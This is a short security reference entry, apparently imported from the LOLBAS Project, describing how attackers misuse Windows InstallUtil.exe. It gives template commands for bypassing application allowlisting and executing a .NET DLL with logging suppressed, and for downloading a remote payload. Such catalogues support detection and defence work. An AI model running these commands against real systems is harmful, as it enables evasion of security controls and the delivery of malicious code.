---
title: "Installutil.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, awl-bypass, download, execute]
---
# Installutil.exe

The Installer tool is a command-line utility that allows you to install and uninstall server resources by executing the installer components in specified assemblies

## How attackers use it
- **AWL Bypass** (T1218.004): Execute the target .NET DLL or EXE.
  `InstallUtil.exe /logfile= /LogToConsole=false /U {PATH:.dll}`
- **Execute** (T1218.004): Execute the target .NET DLL or EXE.
  `InstallUtil.exe /logfile= /LogToConsole=false /U {PATH:.dll}`
- **Download** (T1105): It will download a remote payload and place it in INetCache.
  `InstallUtil.exe {REMOTEURL}`

## Normal locations
- `C:\Windows\Microsoft.NET\Framework\v2.0.50727\InstallUtil.exe`
- `C:\Windows\Microsoft.NET\Framework64\v2.0.50727\InstallUtil.exe`
- `C:\Windows\Microsoft.NET\Framework\v4.0.30319\InstallUtil.exe`
- `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
